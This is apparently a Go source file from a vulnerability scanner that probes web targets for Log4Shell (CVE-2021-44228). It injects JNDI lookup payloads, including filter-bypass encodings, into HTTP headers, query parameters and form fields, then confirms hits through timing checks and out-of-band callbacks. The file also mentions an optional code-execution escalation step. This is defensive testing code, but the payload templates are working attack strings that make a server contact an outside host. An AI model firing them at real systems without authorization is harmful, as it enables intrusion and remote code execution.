// Package log4shell tests for CVE-2021-44228 (Log4Shell) and its
// sibling JNDI-lookup-injection issues: a value logged by a vulnerable
// Log4j2 (or similar JNDI-lookup-capable logging framework) version
// containing `${jndi:ldap://...}` triggers a real, server-side JNDI
// lookup to an attacker-controlled address -- a remote class-loading
// primitive that commonly escalates straight to remote code execution.
//
// This is injected into the request locations real Log4Shell scanners
// and the original disclosure itself target: common HTTP headers
// (User-Agent, X-Forwarded-For, Referer, X-Api-Version -- all
// routinely logged by application/access-log middleware even when no
// application code explicitly reads them) plus query parameters and
// form fields, the same candidate-parameter approach `ssrf`/
// `cmdinjection` already use.
//
// Detection has a real, honest limitation when no OOB provider is
// configured (see the oob.Confirmer wiring further down for when one
// is): without a controllable public LDAP/DNS callback server to poll,
// this can't observe the callback directly on its own. Instead it
// points the JNDI lookup at a
// reserved, guaranteed-unroutable address (240.0.0.0/4, IANA "future
// use" -- RFC 1112) so a real synchronous JNDI lookup attempt blocks
// on a real TCP connection timeout, producing a measurable delay in
// the HTTP response itself, confirmed via the same double-request
// reproduction discipline `cmdinjection`'s timing check uses (a real
// injected delay reproduces; a one-off network/GC fluke essentially
// never does, twice in a row). This only catches a target whose
// logging call blocks synchronously (common, but not universal -- an
// async appender configuration processes the lookup off the request
// thread, invisible to this technique) -- a real, disclosed limitation,
// not a silent gap.
//
// A second, worse limitation, confirmed live against a real target
// (2026-09-08): the blackhole-timing signal has *no discriminating
// power for log4j specifically*. Re-running the identical payload
// against a real, fast-resolving OOB host (a Burp Collaborator domain)
// instead of the blackhole address produced a response time IDENTICAL
// to a baseline request with no payload at all -- proving the delay
// this technique keys on can come from anything that treats the header
// as a network target and tries to connect to it (a WAF/security-
// appliance egress check, an unrelated SSRF-prone code path, hostname
// validation in a reverse proxy) with no vulnerable Log4j anywhere in
// the path. A reproduced delay to the blackhole address is therefore
// only evidence that *something* attempted an outbound connection
// using the injected value -- never evidence it was specifically a
// JNDI lookup -- so severity and wording below must not overclaim.
// Real confirmation requires an actual OOB callback (see the
// canaryDomain option), and the absence of a delay against a real OOB
// host does NOT rule the finding out either (a genuine vulnerable
// lookup to a live listener would also complete fast, indistinguishable
// from no vulnerability at all) -- only a logged interaction on the
// collaborator/interactsh side is conclusive.
//
// TestHeaders/TestParams take an optional oob.Confirmer (internal/oob).
// A timing hit is NEVER reported on its own -- this is OOB-confirm-or-
// drop, exactly like cmdinjection/xxe/ssrf's testBlindOOB. When the
// caller has a real confirmer wired up (bbtool's own Burp MCP
// integration, internal/mcpclient.BurpOOBConfirmer, when the scan's
// BurpMCPAddr is configured and reachable), this package re-fires the
// SAME technique at a real Collaborator-generated host instead of the
// blackhole address, and reports a finding ONLY on a real logged
// interaction (Critical/Exploited:true); a negative result, or an
// unreachable provider, is suppressed. When NO confirmer is configured
// at all, there is nothing that can confirm the hit, so NOTHING is
// reported -- the old Medium/Exploited:false timing-only hedge was a
// false-positive class (confirmed live, 2026-09-08: the signal cannot
// discriminate log4j from unrelated network behavior) and is gone; the
// timing observation survives only on the live-log channel.
package log4shell

import (
	"context"
	"crypto/tls"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/htmlform"
	"bbtool/internal/httpproxy"
	"bbtool/internal/oob"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const (
	SeverityCritical = "critical"
	// SeverityMedium is retained for the severity vocabulary (and tests);
	// this module no longer EMITS a Medium finding, because an unconfirmed
	// blackhole-timing hit can't tell "real JNDI lookup" apart from "some
	// unrelated network-layer behavior touched this header" (see the
	// package doc comment's 2026-09-08 finding) and is therefore dropped,
	// never hedged -- the only persisted finding is the Critical OOB-
	// confirmed one.
	SeverityMedium = "medium"
)

// Finding is one observation from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// blackholeAddr is IANA-reserved "future use" space (240.0.0.0/4) --
// every mainstream OS/network stack refuses to route to it, so a real
// connection attempt reliably times out rather than getting an
// immediate "connection refused" (which would produce no useful delay
// at all).
const blackholeAddr = "240.0.0.1"
const blackholePort = "1389" // the conventional LDAP port malicious JNDI payloads use, though the port itself is never actually reached here

// jndiPayloadTemplates cover the three lookup protocols the original
// Log4Shell disclosure and its later variants used (some WAFs/filters
// block "ldap" specifically but miss "rmi"/"dns"), plus a couple of
// well-documented case/encoding tricks that bypass a naive substring-
// matching filter on the literal string "jndi".
var jndiPayloadTemplates = []string{
	"${jndi:ldap://%s:%s/a}",
	"${jndi:rmi://%s:%s/a}",
	"${jndi:dns://%s:%s/a}",
	"${${lower:j}ndi:ldap://%s:%s/a}",                // ${lower:j} evaluates to "j" -- bypasses a filter checking for the literal "jndi" substring
	"${${::-j}${::-n}${::-d}${::-i}:ldap://%s:%s/a}", // default-value-lookup trick, another common filter bypass
}

func jndiPayload(tmpl string) string {
	return fmt.Sprintf(tmpl, blackholeAddr, blackholePort)
}

// minTimingGap is a var, not a const, so this package's own tests can
// temporarily shrink it (Go tests in one package run sequentially by
// default, so a save-mutate-restore is safe) instead of waiting out a
// real multi-second delay twice per test case. See cmdinjection/
// timing.go and ssrf/portscan.go for why an absolute floor, not just a
// ratio, is what actually matters here.
var minTimingGap = 3 * time.Second

// X-Real-IP/X-Client-IP/Cookie/Origin added 2026-10-23 (a project
// self-audit fork review): all four are commonly logged verbatim by
// real backends (the first two for the identical "client IP behind a
// reverse proxy" reason X-Forwarded-For already covers; Cookie/Origin
// are routinely included in access/audit log lines).
var headerNames = []string{"User-Agent", "X-Forwarded-For", "X-Api-Version", "Referer", "X-Forwarded-Host", "X-Real-IP", "X-Client-IP", "Cookie", "Origin"}

var candidateParamNames = []string{"q", "search", "username", "user", "email", "name", "comment", "message", "query", "input"}

const maxExistingParams = 6
const maxGuessedParams = 6

func newClient(ctx context.Context, timeout time.Duration) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   timeout,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

// timedFetch performs one request and returns how long it took, along
// with the captured raw request -- shared shape every entry point
// below (header/query-param/form-field) reduces to.
type timedFetch func() (elapsed time.Duration, rawReq string, err error)

// doubleConfirmDelay tries fetch, and only reports success once the
// SAME delay reproduces on a second, fresh call -- a one-off slow
// response could be ordinary target/network jitter; a real injected
// blocking connection attempt reproduces deterministically.
func doubleConfirmDelay(baseElapsed time.Duration, gapFloor time.Duration, fetch timedFetch) (elapsed1, elapsed2 time.Duration, rawReq string, ok bool) {
	e1, raw, err := fetch()
	if err != nil || !isDelayed(baseElapsed, e1, gapFloor) {
		return 0, 0, "", false
	}
	e2, _, err := fetch()
	if err != nil || !isDelayed(baseElapsed, e2, gapFloor) {
		return 0, 0, "", false
	}
	return e1, e2, raw, true
}

func isDelayed(baseline, candidate, gapFloor time.Duration) bool {
	return candidate-baseline >= gapFloor
}

// targetStillVolatile takes ONE more plain, unmodified baseline-shaped
// request right after a "reproduced twice" timing hit and reports
// whether the target is STILL slow right now -- confirmed live
// (2026-09-21, gdc-tech.com) against a real false positive this exact
// gap produced: five consecutive PLAIN requests carrying no payload at
// all, sent moments after the scan's own hit, swung from 334ms to
// 21+ seconds with no payload difference whatsoever. minTimingGap (3s)
// and baselineVarianceFloor (2s) both assume ordinary, bounded jitter;
// they say nothing about a target whose OWN latency randomly spans
// tens of seconds, which can make two payload requests "reproduce" a
// delay that has nothing to do with the injected value -- the exact
// same failure shape smuggling.go's own post-hang sanity GET exists to
// rule out. A target that's still slow on a fresh, payload-free
// request right now means the whole signal is target volatility, not
// evidence specific to the injected value.
func targetStillVolatile(baseElapsed, gapFloor time.Duration, plainFetch timedFetch) bool {
	elapsed, _, err := plainFetch()
	return err != nil || isDelayed(baseElapsed, elapsed, gapFloor)
}

// baselineVarianceFloor bounds how much two independent baseline
// samples of the same harmless request are allowed to differ before
// this target's own latency is judged too volatile to trust a timing
// signal against reliably -- the exact same discipline
// cmdinjection/timing.go's identically-named constant exists for (see
// its own doc comment for the live false positive that motivated it,
// partners.glia.com: a coincidentally-slow single baseline sample let
// two independently-slow "injected" samples double-confirm a delay that
// wasn't real). log4shell's timing hedge used a single baseline sample
// too, unfixed until now -- impact here is bounded (it can only ever
// spuriously trigger the already-honestly-labeled Medium/Exploited:false
// "unconfirmed, needs OOB" hedge, never the real OOB-confirmed
// Critical/Exploited:true path), but a volatile target could still make
// that hedge fire noisily often.
const baselineVarianceFloor = 2 * time.Second

// measureBaseline samples fetch twice and returns the higher of the two
// as the baseline to compare candidates against (so a lucky-fast sample
// doesn't understate what "normal" looks like) -- ok is false when the
// two disagree by more than baselineVarianceFloor, or either errors.
func measureBaseline(fetch timedFetch) (baseline time.Duration, ok bool) {
	e1, _, err := fetch()
	if err != nil {
		return 0, false
	}
	e2, _, err := fetch()
	if err != nil {
		return 0, false
	}
	if absDuration(e2-e1) >= baselineVarianceFloor {
		return 0, false
	}
	if e2 > e1 {
		return e2, true
	}
	return e1, true
}

func absDuration(d time.Duration) time.Duration {
	if d < 0 {
		return -d
	}
	return d
}

// resolveTimingHit decides what a double-confirmed timing hit at
// location actually becomes, given confirmer (nil when no OOB
// provider is configured for this scan).
//
// A blackhole-timing hit is NEVER a finding on its own. This exact
// signal has no discriminating power for log4j: a WAF/security-scanner
// egress check, unrelated SSRF-prone code, or reverse-proxy hostname
// validation reproduces it with no vulnerable Log4j anywhere in the path
// (confirmed live, 2026-09-08). So this module is OOB-confirm-or-drop,
// exactly like cmdinjection/xxe/ssrf's own testBlindOOB: the ONLY thing
// it ever persists as a Finding is a real, Collaborator-logged
// interaction (buildConfirmedFinding, Critical/Exploited:true).
//
//   - confirmer == nil (no OOB provider wired): nothing is reportable --
//     the timing observation is sent to the live-log channel only and
//     (nil, false) is returned. The old Medium/Exploited:false timing-
//     only hedge was a false-positive class and is gone.
//   - confirmer set, sendOOB triggers a REAL logged interaction:
//     (Critical/Exploited:true finding with real evidence, true).
//   - confirmer set, no interaction arrives: (nil, false) -- SUPPRESSED.
//   - confirmer set but unreachable/erroring (Burp closed, etc.):
//     nothing can be confirmed, so (nil, false) -- the timing signal is
//     logged, never persisted, since it has no standalone evidentiary
//     value to fall back to.
//
// The bool return tells the caller whether to stop searching this
// location/template combination (true, only on a confirmed finding) or
// keep trying other templates (false).
func resolveTimingHit(ctx context.Context, confirmer oob.Confirmer, agg *AggressiveConfig, location, tmpl, payload, targetURL, rawReq string, baseElapsed, e1, e2 time.Duration, fire func(value string) error, onAttempt func(string)) (*Finding, bool) {
	timingNote := fmt.Sprintf("timing anomaly in %s (baseline=%s, injected=%s/%s)", location, baseElapsed.Round(time.Millisecond), e1.Round(time.Millisecond), e2.Round(time.Millisecond))
	if confirmer == nil {
		if onAttempt != nil {
			onAttempt(timingNote + " -- no OOB provider configured, so this cannot be confirmed as Log4Shell (timing alone has no discriminating power for log4j); not reporting")
		}
		return nil, false
	}
	// sendOOB re-fires THIS location/template's JNDI payload with the
	// blackhole address swapped for a real, Confirmer-minted callback host,
	// so a genuine lookup produces a real logged DNS/LDAP interaction.
	sendOOB := func(host string) error {
		return fire(fmt.Sprintf(tmpl, host, blackholePort))
	}
	confirmed, detail, err := confirmer.Confirm(ctx, sendOOB)
	if err != nil {
		if onAttempt != nil {
			onAttempt(timingNote + " -- OOB provider unreachable (" + err.Error() + "); cannot confirm, not reporting")
		}
		return nil, false
	}
	if !confirmed {
		return nil, false
	}
	// The JNDI lookup is now genuinely confirmed (a real OOB callback for
	// the Confirmer-minted host arrived -- proof the server evaluated the
	// expression and attempted the outbound connection). When the operator
	// opted into aggressive exploitation, escalate that proven-reachable
	// lookup to a real, BENIGN code-execution proof before settling for the
	// lookup-only finding. A blocked/failed escalation (the COMMON case on a
	// modern JDK, which refuses remote codebase classloading by default)
	// falls back to the unchanged JNDI-confirmed finding -- it never
	// downgrades, loosens, or fabricates RCE.
	if agg != nil {
		if rf := attemptRCE(ctx, confirmer, agg, location, tmpl, payload, targetURL, rawReq, fire, onAttempt); rf != nil {
			return rf, true
		}
	}
	f := buildConfirmedFinding(location, payload, targetURL, rawReq, detail)
	return &f, true
}

// TestHeaders tries every jndiPayloadTemplates entry in every
// headerNames header against pageURL, stopping once a timing hit
// resolves to an actual reportable outcome (see resolveTimingHit) --
// when confirmer is available, a hit that resolves to "suppressed"
// (no real OOB interaction) doesn't stop the search; other templates/
// headers keep being tried.
func TestHeaders(ctx context.Context, pageURL string, confirmer oob.Confirmer, agg *AggressiveConfig, onAttempt func(string)) []Finding {
	client := newClient(ctx, minTimingGap+10*time.Second)
	plainFetch := func() (time.Duration, string, error) {
		return timedRequest(ctx, client, http.MethodGet, pageURL, nil, "", "")
	}
	baseElapsed, ok := measureBaseline(plainFetch)
	if !ok {
		return nil
	}

	for _, headerName := range headerNames {
		for _, tmpl := range jndiPayloadTemplates {
			if ctx.Err() != nil {
				return nil
			}
			payload := jndiPayload(tmpl)
			if onAttempt != nil {
				onAttempt("trying Log4Shell/JNDI payload in header " + headerName + " at " + pageURL)
			}
			fetch := func() (time.Duration, string, error) {
				return timedRequest(ctx, client, http.MethodGet, pageURL, nil, headerName, payload)
			}
			e1, e2, rawReq, ok := doubleConfirmDelay(baseElapsed, minTimingGap, fetch)
			if !ok {
				continue
			}
			if targetStillVolatile(baseElapsed, minTimingGap, plainFetch) {
				// The target itself is still slow on a fresh, payload-free
				// request right now -- the "reproduced twice" delay is
				// target-wide volatility, not evidence tied to this
				// specific injected value (confirmed live, gdc-tech.com,
				// see targetStillVolatile's own doc comment). Keep trying
				// other templates/headers rather than reporting noise.
				continue
			}
			if onAttempt != nil && confirmer != nil {
				onAttempt("timing hit in header " + headerName + " -- verifying with a real OOB callback before reporting")
			}
			fire := func(value string) error {
				_, _, err := timedRequest(ctx, client, http.MethodGet, pageURL, nil, headerName, value)
				return err
			}
			finding, stop := resolveTimingHit(ctx, confirmer, agg, "header "+headerName, tmpl, payload, pageURL, rawReq, baseElapsed, e1, e2, fire, onAttempt)
			if !stop {
				continue // suppressed: a real OOB check found no interaction -- keep trying other templates/headers
			}
			return []Finding{*finding}
		}
	}
	return nil
}

// TestParams mirrors TestHeaders for query parameters and (if form is
// non-nil) form fields.
func TestParams(ctx context.Context, pageURL string, form *htmlform.Form, confirmer oob.Confirmer, agg *AggressiveConfig, onAttempt func(string)) []Finding {
	client := newClient(ctx, minTimingGap+10*time.Second)
	u, err := url.Parse(pageURL)
	if err != nil || u.Scheme == "" {
		return nil
	}

	plainFetch := func() (time.Duration, string, error) {
		return timedRequest(ctx, client, http.MethodGet, u.String(), nil, "", "")
	}
	baseElapsed, ok := measureBaseline(plainFetch)
	if !ok {
		return nil
	}
	for _, name := range candidateQueryParams(u) {
		for _, tmpl := range jndiPayloadTemplates {
			if ctx.Err() != nil {
				return nil
			}
			payload := jndiPayload(tmpl)
			testVals := url.Values{}
			for k, v := range u.Query() {
				testVals[k] = v
			}
			testVals.Set(name, payload)
			testURL := *u
			testURL.RawQuery = testVals.Encode()

			if onAttempt != nil {
				onAttempt("trying Log4Shell/JNDI payload in parameter " + name + " at " + testURL.String())
			}
			fetch := func() (time.Duration, string, error) {
				return timedRequest(ctx, client, http.MethodGet, testURL.String(), nil, "", "")
			}
			e1, e2, rawReq, ok := doubleConfirmDelay(baseElapsed, minTimingGap, fetch)
			if !ok {
				continue
			}
			if targetStillVolatile(baseElapsed, minTimingGap, plainFetch) {
				continue // whole target still slow right now -- see TestHeaders' identical guard
			}
			fire := func(value string) error {
				oobVals := url.Values{}
				for k, v := range u.Query() {
					oobVals[k] = v
				}
				oobVals.Set(name, value)
				oobURL := *u
				oobURL.RawQuery = oobVals.Encode()
				_, _, err := timedRequest(ctx, client, http.MethodGet, oobURL.String(), nil, "", "")
				return err
			}
			finding, stop := resolveTimingHit(ctx, confirmer, agg, "parameter "+name, tmpl, payload, testURL.String(), rawReq, baseElapsed, e1, e2, fire, onAttempt)
			if !stop {
				continue
			}
			return []Finding{*finding}
		}
	}

	if form == nil {
		return nil
	}
	actionURL, err := form.ResolveAction(pageURL)
	if err != nil {
		actionURL = pageURL
	}
	method := strings.ToUpper(strings.TrimSpace(form.Method))
	if method == "" {
		method = http.MethodPost
	}
	baseline := url.Values{}
	for _, in := range form.Inputs {
		// Never invent a synthetic value for a credential field (see
		// htmlform.Input.IsCredentialField and the target-loop's own
		// identical guard below) -- submit whatever it already held,
		// possibly empty, rather than risk setting the logged-in
		// account's real password/email/username to a synthesized
		// placeholder.
		if in.IsCredentialField() {
			baseline.Set(in.Name, in.Value)
			continue
		}
		baseline.Set(in.Name, in.SyntheticValue())
	}
	plainFormFetch := func() (time.Duration, string, error) {
		return timedRequest(ctx, client, method, actionURL, strings.NewReader(baseline.Encode()), "", "")
	}
	baseFormElapsed, ok := measureBaseline(plainFormFetch)
	if !ok {
		return nil
	}
	for _, in := range form.Inputs {
		if in.Type == "submit" || in.Type == "button" || in.Type == "file" || in.Type == "hidden" {
			continue
		}
		if in.IsCredentialField() {
			continue
		}
		for _, tmpl := range jndiPayloadTemplates {
			if ctx.Err() != nil {
				return nil
			}
			payload := jndiPayload(tmpl)
			attempt := url.Values{}
			for k, v := range baseline {
				attempt[k] = v
			}
			attempt.Set(in.Name, payload)

			if onAttempt != nil {
				onAttempt("trying Log4Shell/JNDI payload in form field " + in.Name + " at " + actionURL)
			}
			fetch := func() (time.Duration, string, error) {
				return timedRequest(ctx, client, method, actionURL, strings.NewReader(attempt.Encode()), "", "")
			}
			e1, e2, rawReq, ok := doubleConfirmDelay(baseFormElapsed, minTimingGap, fetch)
			if !ok {
				continue
			}
			if targetStillVolatile(baseFormElapsed, minTimingGap, plainFormFetch) {
				continue // whole target still slow right now -- see TestHeaders' identical guard
			}
			fire := func(value string) error {
				oobAttempt := url.Values{}
				for k, v := range baseline {
					oobAttempt[k] = v
				}
				oobAttempt.Set(in.Name, value)
				_, _, err := timedRequest(ctx, client, method, actionURL, strings.NewReader(oobAttempt.Encode()), "", "")
				return err
			}
			finding, stop := resolveTimingHit(ctx, confirmer, agg, "form field "+in.Name, tmpl, payload, actionURL, rawReq, baseFormElapsed, e1, e2, fire, onAttempt)
			if !stop {
				continue
			}
			return []Finding{*finding}
		}
	}
	return nil
}

func candidateQueryParams(u *url.URL) []string {
	vals := u.Query()
	names := make([]string, 0, len(vals))
	for name := range vals {
		names = append(names, name)
	}
	if len(names) > maxExistingParams {
		names = names[:maxExistingParams]
	}
	guessed := 0
	for _, name := range candidateParamNames {
		if guessed >= maxGuessedParams {
			break
		}
		if _, exists := vals[name]; exists {
			continue
		}
		names = append(names, name)
		guessed++
	}
	return names
}

func timedRequest(ctx context.Context, client *http.Client, method, targetURL string, body *strings.Reader, headerName, headerValue string) (time.Duration, string, error) {
	var req *http.Request
	var err error
	if body != nil {
		req, err = http.NewRequestWithContext(ctx, method, targetURL, body)
		if err == nil {
			req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
		}
	} else {
		req, err = http.NewRequestWithContext(ctx, method, targetURL, nil)
	}
	if err != nil {
		return 0, "", err
	}
	if headerName != "" {
		req.Header.Set(headerName, headerValue)
	}
	rawReq := rawreq.Capture(req)
	start := time.Now()
	resp, err := client.Do(req)
	elapsed := time.Since(start)
	if err != nil {
		return elapsed, rawReq, err
	}
	resp.Body.Close()
	return elapsed, rawReq, nil
}

// buildConfirmedFinding is what a timing hit becomes once a REAL,
// Collaborator-logged interaction confirms it -- the ONLY thing this
// module ever persists as a Finding. It is genuine proof the server made
// an outbound DNS/LDAP/RMI connection attempt using the injected JNDI
// payload, so severity/Exploited reflect that directly. A bare timing
// anomaly with no such interaction is dropped (see resolveTimingHit),
// not hedged into a Medium finding, because it has no discriminating
// power for log4j on its own.
func buildConfirmedFinding(location, payload, targetURL, rawReq, interactionDetail string) Finding {
	return Finding{
		Title:    "Log4Shell/JNDI injection CONFIRMED via real OOB callback in " + location,
		Severity: SeverityCritical, Exploited: true,
		Description: fmt.Sprintf("Setting %s to %q, with the JNDI target pointed at a real Burp Collaborator domain instead "+
			"of a reserved/unroutable address, produced an ACTUAL logged interaction (DNS lookup, LDAP, or RMI connection) "+
			"from the target's own infrastructure -- not a timing guess. This is genuine, mechanical proof the server "+
			"evaluated the injected JNDI expression and attempted the resulting outbound connection, the real mechanism "+
			"behind CVE-2021-44228 (Log4Shell). See the Evidence field for Burp's own real interaction record.",
			location, payload),
		Evidence: interactionDetail,
		URL:      targetURL, RawRequest: rawReq,
	}
}
